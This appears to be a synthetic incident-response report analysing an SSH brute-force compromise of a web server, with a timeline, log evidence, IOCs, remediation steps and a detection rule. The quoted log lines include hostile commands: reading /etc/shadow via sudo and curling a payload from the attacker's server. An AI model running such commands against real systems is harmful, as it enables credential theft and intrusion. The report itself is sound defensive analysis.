# Report 01 — SSH Brute-Force Investigation with Compromise

## Executive summary

Analysis of an SSH authentication log (`auth.log`, 377 lines) from a web server identified a successful brute-force attack in the early hours of Dec 26. An external IP made 214 password attempts, compromised the `deploy` account, escalated privileges via `sudo`, read the password-hash file (`/etc/shadow`), and downloaded a payload from an attacker-controlled server. The malicious session lasted about 15 minutes.

> A synthetic scenario created for study and portfolio purposes, based on real attack patterns observed in SOCs.

## Scope and method

- **Source:** `auth.log` from the `servidor-web` server (377 events, Dec 26).
- **Tools:** Linux terminal — `grep`, `sort`, `uniq`, `head`.
- **Investigation questions:** was there an attack? Where did it come from? Did it get in? What did it do inside?

## Timeline

| Time | Event |
|---|---|
| 02:13:00 | First password failure (`backup`) from `185.220.101.47` |
| 02:13–02:47 | 214 password failures from the same IP, against 10 users |
| 02:47:12 | **Success:** `Accepted password for deploy` from the attacker IP |
| 02:47:13 | Session opened for `deploy` |
| 02:49:03 | `sudo /usr/bin/id` — privilege reconnaissance |
| 02:49:40 | `sudo /bin/cat /etc/shadow` — password hashes read |
| 02:51:17 | `curl http://185.220.101.47:8080/payload.sh` — payload download |
| 03:02:55 | Attacker disconnected |

## Evidence

### 1. Brute force concentrated in a single IP

Password-failure count by source IP:

```
214 185.220.101.47
  5 192.168.1.15
  2 192.168.1.22
  1 192.168.1.30
```

The internal IPs total 8 failures — a pattern consistent with legitimate users mistyping their passwords. The 214 failures from the external IP, in 34 minutes and in the middle of the night, characterize automated brute force.

### 2. Targeted users: a dictionary of generic accounts

```
30 postgres    21 backup     19 ftpuser
26 oracle      21 admin      18 deploy
22 user        19 test        2 rodolfo
22 ubuntu      19 root        2 maria.silva
                              1 agatha
```

The attacker tested service accounts and default users (`postgres`, `oracle`, `ubuntu`, `root`, `admin`...), including nonexistent accounts (`Invalid user oracle`, `Invalid user test`). The compromised account, `deploy`, fell after only 18 attempts — a sign of a weak or predictable password.

### 3. Compromise and post-exploitation

```
Dec 26 02:47:12 servidor-web sshd[2539]: Accepted password for deploy from 185.220.101.47 port 51234 ssh2
Dec 26 02:49:03 servidor-web sshd[2548]: deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id
Dec 26 02:49:40 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/cat /etc/shadow
Dec 26 02:51:17 servidor-web sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl http://185.220.101.47:8080/payload.sh -o /tmp/payload.sh
Dec 26 03:02:55 servidor-web sshd[2210]: Disconnected from user deploy 185.220.101.47 port 51234
```

The `deploy` account held apparently unrestricted `sudo` privilege, which allowed the attacker to operate as root immediately after login.

### 4. Legitimate traffic as a baseline

The other accepted logins occurred during business hours, with named users (`joao.santos`, `rodolfo`, `maria.silva`, `agatha`) from internal IPs and from a recurring external IP (`187.44.120.8`), consistent with home office/VPN use. The contrast reinforces how anomalous the 02:47 session was.

## Impact

- **Every user's credentials exposed:** with the `/etc/shadow` hashes, the attacker can crack passwords offline and return as any user, including administrators.
- **Likely persistence:** the `payload.sh` download suggests a backdoor or malware installation; the server must be treated as fully compromised.
- **Excessive privilege:** a service account (`deploy`) with unrestricted `sudo` turned a weak password into root access.

## Indicators of compromise (IOCs)

- Attacker IP: `185.220.101.47`
- Payload URL: `http://185.220.101.47:8080/payload.sh`
- Compromised account: `deploy`
- Attack window: Dec 26, 02:13–03:02

## Recommended containment and response

1. Isolate the server from the network and preserve evidence (forensic image) before any cleanup.
2. Block the IP `185.220.101.47` at the firewall and hunt for the same IP on other assets.
3. Disable the `deploy` account and **force a password change for all users** (the hashes leaked).
4. Treat the host as compromised: rebuild it from a clean image rather than merely removing the payload.
5. Review accounts with `sudo`, applying least privilege.

## Prevention

- SSH authentication by key only, with password login disabled; MFA where possible.
- Fail2ban or equivalent: automatic blocking after a few failures.
- Strong, unique passwords for service accounts; ideally, no interactive login.
- Restrict SSH via VPN or an IP allowlist; changing the default port reduces noise but does not replace the items above.
- Real-time alerts for: many failures per IP, logins outside business hours, and reads of `/etc/shadow`.

## Suggested detection rule

Alert when a single external IP generates **≥ 10 password failures in 5 minutes**, or when there is an **accepted login after ≥ 5 failures** from the same IP — the second criterion would have detected this compromise the minute it happened.

## Lessons learned

- Brute force is recognized by the whole picture: volume, time of day, external IP, and generic/nonexistent users.
- An "Accepted" after many failures is the most important event in the log — it is the boundary between attempt and intrusion.
- Post-exploitation leaves its own traces (`sudo`, unusual commands, external downloads) that reveal the real impact.
- A legitimate-traffic baseline is what allows separating noise from attack.
